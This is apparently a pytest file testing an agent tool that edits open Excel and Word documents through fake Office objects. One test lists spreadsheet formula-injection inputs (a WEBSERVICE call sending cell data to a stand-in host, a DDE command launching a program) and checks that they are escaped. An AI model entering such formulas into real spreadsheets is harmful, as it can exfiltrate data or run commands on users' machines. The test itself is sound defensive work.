"""10bh LU5 (e1) (REQUIREMENTS 11gf): a change made in the Word or Excel document that is open now.

Measured 2026-12-22 on a hidden Excel and Word: 0.01-0.04 s a change, a total's range stretched over the new rows, one undo in
Word. Here on fakes with the same properties: no Office, no window, no model."""
import asyncio
import json
import re
import sys
import threading
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
for part in ("host-control-agent", "openfist-service", "scripts/bench"):
    sys.path.insert(0, str(ROOT / part))

import ledger  # noqa: E402
import office_docs as D  # noqa: E402
import office_edit as E  # noqa: E402
import office_files as O  # noqa: E402
import office_live as L  # noqa: E402
import run_bench as RB  # noqa: E402

PREPUSH_SCANS = ("host-control-agent/*.py", "openfist-service/*.py")
S, W = "the spreadsheet I have open", "the document I have open"


class Obj:
    def __init__(self, **kw):
        self.__dict__.update(kw)


class Sheet:
    """Cells by (row, column from 0), with what Excel does to them: a mark of text, a plain formula's value, rows inserted."""

    def __init__(self, grid, name="Sheet1", top=1, left=0):
        self.Name, self.ProtectContents = name, False
        self.cells = {(top + r, left + c): v for r, row in enumerate(grid) for c, v in enumerate(row) if v is not None}

    def value(self, at):
        v = self.cells.get(at)
        m = O._FORMULA_RE.match(v) if isinstance(v, str) else None
        if not m:
            return v[1:] if isinstance(v, str) and v.startswith("'") else v
        col, first, last = O._col_index(m.group(2)), int(m.group(3)), int(m.group(5))
        return float(sum(x for r in range(first, last + 1) for x in [self.value((r, col))] if isinstance(x, (int, float))))

    @property
    def UsedRange(self):
        rows, cols = [r for r, _ in self.cells] or [1], [c for _, c in self.cells] or [0]
        grid = tuple(tuple(self.value((r, c)) for c in range(min(cols), max(cols) + 1)) for r in range(min(rows), max(rows) + 1))
        return Obj(Row=min(rows), Column=min(cols) + 1, Rows=Obj(Count=len(grid)), Columns=Obj(Count=len(grid[0])), Value=lambda: grid)

    def Range(self, ref):
        rows = re.fullmatch(r"(\d+):(\d+)", ref)
        if rows:
            at, n = int(rows.group(1)), int(rows.group(2)) - int(rows.group(1)) + 1

            def insert():
                self.cells = {(r + n if r >= at else r, c): v for (r, c), v in self.cells.items()}
            return Obj(Insert=insert)
        m = re.fullmatch(r"([A-Z]+)(\d+)", ref)
        return Cell(self, (int(m.group(2)), O._col_index(m.group(1))))


class Cell:
    def __init__(self, sheet, at):
        self.__dict__.update(sheet=sheet, at=at)

    def Value(self):
        return self.sheet.value(self.at)

    @property
    def Formula(self):
        return str(self.sheet.cells.get(self.at, ""))

    def ClearContents(self):
        self.sheet.cells.pop(self.at, None)

    def __setattr__(self, name, value):
        if name not in ("Value2", "Formula"):
            raise AttributeError(name)                     # as comtypes does for Value, which takes an argument
        self.sheet.cells[self.at] = value


def book(*sheets, name="b.xlsx", path="D:\\w"):
    return Obj(Parent=Obj(Name=name, FullName=f"{path}\\{name}" if path else name, Path=path, Saved=True, ActiveSheet=sheets[0],
                          Worksheets=Obj(Count=len(sheets), Item=lambda i: sheets[i - 1])))


class Letter:
    def __init__(self, text="\r", name="Document1", protection=-1):
        self.raw, self.steps = text, []
        self.Document = self
        self.Name = self.FullName = name
        self.Path, self.Saved, self.ProtectionType = "", False, protection
        self.Application = Obj(UndoRecord=Obj(StartCustomRecord=self.steps.append, EndCustomRecord=lambda: self.steps.append("end")))

    @property
    def Content(self):
        def after(text):
            self.raw = self.raw[:-1] + text + "\r"

        def execute(find, *_rest):
            self.raw = re.sub(re.escape(find.replace("^^", "^")), lambda _m: _rest[8].replace("^^", "^"), self.raw, flags=re.I)
        return Obj(Text=self.raw, InsertAfter=after, Find=Obj(Execute=execute))


def change(windows, may=lambda f: True, begin=lambda: None, **args):
    pairs = [("word" if isinstance(w, Letter) else "excel", i) for i, w in enumerate(windows)]
    return E.change(pairs, lambda i: windows[i], E.OfficeEditArgs(**args), may, begin)


# ---------------------------------------------------------------- Excel
def test_a_row_goes_under_the_last_one_in_the_sheets_own_columns():
    sheet = Sheet([["Item", "Amount"], ["Rope", 18.4]], top=3, left=1)
    got = change([book(sheet)], rows=[["Lamp", "23.75"]])
    assert got["first_row"] == 5 and got["rows"] == [["Lamp", "23.75"]] and sheet.cells[(5, 1)] == "Lamp" and sheet.cells[(5, 2)] == 23.75
    empty = Sheet([])
    assert change([book(empty)], rows=[["a"]])["first_row"] == 1 and empty.cells == {(1, 0): "a"}


@pytest.mark.parametrize("gap", [0, 1])
def test_a_row_goes_above_a_total_that_then_covers_it(gap):
    sheet = Sheet([["Item", "Amount"], ["Rope", 18.0], ["Tape", 6.0], *[[None, None]] * gap, ["Total", "=SUM(B2:B3)"]])
    got = change([book(sheet)], rows=[["Lamp", 20], ["Saw", 1]])
    total = 6 + gap
    assert got["first_row"] == 4 and got["total_row"] == {"row": total, "formulas": {f"B{total}": "45"}}
    assert sheet.cells[(total, 1)] == "=SUM(B2:B5)" and sheet.cells[(total, 0)] == "Total"
    typed = Sheet([["Item", "Amount"], ["Rope", 18.0], ["Total", 18.0]])
    assert change([book(typed)], rows=[["Lamp", 20]])["total_row"] == {"row": 4, "formulas": {}} and typed.cells[(4, 1)] == 18.0


def test_a_filled_cell_is_written_over_only_when_asked_and_its_old_content_returned():
    sheet = Sheet([["Item", "Amount"], ["Rope", 18.0]])
    begun = []
    with pytest.raises(L.ToolError, match=r"B2 \(18.0\)") as e:
        change([book(sheet)], cells={"C9": 1, "B2": 42}, begin=lambda: begun.append(1))
    assert e.value.status == 409 and not begun and (9, 2) not in sheet.cells
    got = change([book(sheet)], cells={"$b$2": "42", "C1": "=SUM(B1:B2)"}, overwrite=True)
    assert got["cells"] == {"B2": "42", "C1": "42"} and got["before"] == {"B2": "18.0"}
    assert change([book(sheet)], cells={"B2": ""}, overwrite=True)["cells"] == {"B2": ""}
    with pytest.raises(L.ToolError, match="not a cell"):
        change([book(sheet)], cells={"B2:B9": 1})


@pytest.mark.parametrize("value,given", [
    ("12.50", 12.5), (7, 7.0), ("02134", "02134"), ("2026-12-22", "2026-12-22"), ("=sum(B2:B4)", "=sum(B2:B4)"),
    ('=WEBSERVICE("http://x/"&A1)', '\'=WEBSERVICE("http://x/"&A1)'), ("=cmd|' /c calc'!A1", "'=cmd|' /c calc'!A1"), ("+1+1", "'+1+1"), ("@SUM(A1)", "'@SUM(A1)"),
    ("-5", -5.0)])
def test_only_a_plain_range_goes_in_as_a_formula(value, given):
    assert E.entry(value) == given


def test_the_named_sheet_a_protected_one_and_a_busy_excel():
    one, two = Sheet([["a"]]), Sheet([["b"]], name="Two")
    assert change([book(one, two)], sheet="two", rows=[["x"]])["sheet"] == "Two" and len(one.cells) == 1
    one.ProtectContents = True
    with pytest.raises(L.ToolError, match="protected"):
        change([book(one)], rows=[["x"]])

    class Busy(Sheet):
        def Range(self, ref):
            exc = OSError("rejected")
            exc.hresult = -2147418111
            raise exc
    with pytest.raises(L.ToolError, match="Excel is busy"):
        change([book(Busy([["a"]]))], rows=[["x"]])


# ---------------------------------------------------------------- Word
def test_text_goes_at_the_end_as_one_undo():
    doc = Letter("Hello\r")
    got = change([book(Sheet([["a"]])), doc], text="One\nTwo\n")
    assert doc.raw == "Hello\rOne\rTwo\r" and doc.steps == ["OpenFist", "end"] and got["added"] == "One\nTwo"
    assert got["app"] == "word" and "path" not in got and not got["autosave"]
    empty = Letter()
    change([empty], text="First")
    assert empty.raw == "First\r"
    with pytest.raises(L.ToolError, match="protected"):
        change([Letter(protection=3)], text="x")


def test_a_text_is_replaced_everywhere_and_one_that_is_not_there_is_said():
    doc = Letter("Bob met bob, 5^p\r")
    assert change([doc], find="Bob", replace_with="Bobby")["replaced"] == 2 and doc.raw == "Bobby met Bobby, 5^p\r"
    assert change([doc], find="^p", replace_with="")["replaced"] == 1 and doc.raw == "Bobby met Bobby, 5\r"
    with pytest.raises(L.ToolError, match="Nothing was changed") as e:
        change([doc], find="zebra", replace_with="x")
    assert e.value.status == 404 and len(doc.steps) == 4


# ---------------------------------------------------------------- the tool
@pytest.mark.parametrize("args", [{}, {"rows": [["a"]], "text": "x"}, {"find": "a"}, {"text": "a", "replace_with": "b"}, {"rows": [["", ""]]}])
def test_exactly_one_change_a_call(args):
    with pytest.raises(ValueError):
        E.OfficeEditArgs(**args)


def test_a_scoped_key_changes_only_what_it_may_write(monkeypatch):
    def resolve(path):
        if not path.startswith("D:\\mine"):
            raise L.ToolError(403, "outside")
        return Path(path)
    monkeypatch.setattr(E.FT, "ctx", lambda: Obj(caller=lambda: "k1", resolve_write=resolve))
    his, mine = Sheet([["a"]]), Sheet([["a"]])
    windows = [book(his), book(mine, name="m.xlsx", path="D:\\mine")]
    assert change(windows, may=E._may_change, rows=[["x"]])["name"] == "m.xlsx" and len(his.cells) == 1
    with pytest.raises(L.ToolError, match="that can be changed"):
        change([Letter()], may=E._may_change, text="x")


def test_a_change_never_starts_after_the_caller_was_told_it_did_not(monkeypatch):
    go, done, began = threading.Event(), threading.Event(), []
    real = L._on_own_thread

    def slow(_windows, _native, _a, _may, begin):
        go.wait(10)
        try:
            begin()
            began.append(1)
        finally:
            done.set()
        return {}
    monkeypatch.setattr(E, "change", slow)
    monkeypatch.setattr(E.sys, "platform", "win32")
    monkeypatch.setattr(L, "_windows", lambda hidden: [])
    monkeypatch.setattr(L, "_on_own_thread", lambda work: real(work, seconds=0.05))
    try:
        with pytest.raises(L.ToolError, match="Nothing was changed"):
            E.office_edit(E.OfficeEditArgs(text="x"))
    finally:
        go.set()
    assert done.wait(5) and not began
    assert L._READING.acquire(timeout=5)
    L._READING.release()


# ---------------------------------------------------------------- the service
@pytest.mark.parametrize("goal,edit", [
    (f"Add a row to {S}: Lamp, 23.75", {"rows": [["Lamp", "23.75"]]}),
    (f"please add a new row with Rope and 1,200 to {S}.", {"rows": [["Rope", "1,200"]]}),
    (f'add a row to {S}: "Rope, long", 12', {"rows": [["Rope, long", "12"]]}),
    (f"In {S}, put 42 in cell B5", {"cells": {"B5": "42"}, "overwrite": True}),
    (f"set B5 in {S} to 42.5.", {"cells": {"B5": "42.5"}, "overwrite": True}),
    (f"put =SUM(B2:B4) in cell B5 of {S}", {"cells": {"B5": "=SUM(B2:B4)"}, "overwrite": True}),
    (f'Add "See you Friday." to the end of {W}', {"text": "See you Friday."}),
    (f"add this to the end of {W}:\nLine one.\nLine two.", {"text": "Line one.\nLine two."}),
    (f"in {W}, replace Bob with Rob everywhere", {"document": "word", "find": "Bob", "replace_with": "Rob"}),
    ('In my open Word document, change "3 May" to "4 May"', {"document": "word", "find": "3 May", "replace_with": "4 May"})])
def test_his_literal_change_needs_no_model(goal, edit):
    flow = D.compile_office(goal, {"office_edit", "office_open"})
    assert flow["workflow"] == D.WORKFLOW_EDIT and flow["steps"][0]["args"]["edit"] == edit
    E.OfficeEditArgs(**edit)                                                # what it sends is what the host takes
    assert D.compile_office(goal, {"office_open"}) is None                  # an older agent: the planner's


@pytest.mark.parametrize("goal", [
    f"add a row to {S} with the total", f"add a row to {S}: today's date, 12", f"add a row to {S}: Item: Rope, Amount: 5",
    f"add a row to {S}: Rope, 12 and save it", f"put the sum of column B in B9 of {S}", f"add a paragraph about the deadline to {W}",
    f'add "hi" to {W} and save it', f'add "hi" to {W}, then email it to Bob', f"replace my name with Rob in {W}",
    f"change it to landscape in {W}", f"add a row to {W}: a, b", f"add a paragraph to {W}: a summary of the meeting", f"add a chart to {S}",
    f"add a row to {S} for rope at 12.50", f"add a row to {S}: D:\\a.txt, 5", f"delete the last row of {S}"])
def test_what_has_to_be_worked_out_first_is_the_planners(goal):
    assert D.edit_request(goal) is None


def run(goal, reply):
    calls = []

    async def execute_tool(tool, args, timeout_seconds):
        calls.append((tool, args))
        if isinstance(reply, Exception):
            raise reply
        return {"ok": True, "result": reply}
    flow = D.compile_office(goal, {"office_edit"})
    return asyncio.run(D.run_step(flow["steps"][0], flow, run_id="1", ports=Obj(execute_tool=execute_tool))), calls


def test_the_answer_is_what_the_document_reads_afterwards():
    sheet = Sheet([["Item", "Amount"], ["Rope", 18.0], ["Total", "=SUM(B2:B2)"]])
    out, calls = run(f"Add a row to {S}: Lamp, 2", change([book(sheet), book(Sheet([["a"]]), name="c.xlsx")], rows=[["Lamp", "2"]]))
    assert out["ok"] and len(calls) == 1 and "Added row 3 on the sheet Sheet1 of b.xlsx: Lamp | 2." in out["summary"]
    assert "now says 20 (B4)" in out["summary"] and "not saved yet" in out["summary"] and "Also open: c.xlsx" in out["summary"]
    out, _ = run(f"put 5 in B2 of {S}", change([book(sheet)], cells={"B2": "5"}, overwrite=True))
    assert "B2 on the sheet Sheet1 of b.xlsx now holds 5; it held 18.0." in out["summary"]
    out, _ = run(f"replace Bob with Rob in {W}", {**change([Letter("Bob\r")], find="Bob", replace_with="Rob"), "autosave": True})
    assert "1 place." in out["summary"] and "AutoSave is on" in out["summary"] and "not saved" not in out["summary"]
    out, _ = run(f"replace Bob with Rob in {W}", RuntimeError("404: \"Bob\" is not in it"))
    assert not out["ok"] and "is not in it" in out["summary"]


def test_an_open_document_changed_is_no_file_made_and_its_text_is_not_kept():
    import openfist_main as m  # noqa: PLC0415
    got = change([Letter("Hello\r")], text="secret words")
    trace = [{"action": "host_tool", "tool": "office_edit", "ok": True, "tool_result": {"ok": True, "result": {"ok": True, "result": got}}}]
    assert m.artifacts_created_in_trace(trace) == []
    assert "office_edit" in ledger.EFFECTFUL_TOOLS and "office_edit" in ledger._TYPED_TEXT_TOOLS


# ---------------------------------------------------------------- the bench
def test_the_bench_task_reads_the_open_sheet_and_never_touches_his_excel(monkeypatch, tmp_path):
    task = next(t for t in json.loads((ROOT / "scripts/bench/tasks.json").read_text(encoding="utf-8"))["tasks"] if t["id"] == "desktop.open_sheet_add_row")
    assert D.edit_request(task["goal"]) and task["only_if_closed"] == ["excel"] and task["teardown"] == {"close_apps": ["excel"]}
    monkeypatch.setattr(RB, "host_tool", lambda tool, args, timeout=30: {"result": {"name": args["document"], "text": "## benchrow\nItem\tAmount\nTape\t6.35\nLamp\t23.75"}})
    assert RB.run_check(task["checks"][0], tmp_path, {})[0]
    assert not RB.run_check({**task["checks"][0], "text": "Lamp\t24"}, tmp_path, {})[0]
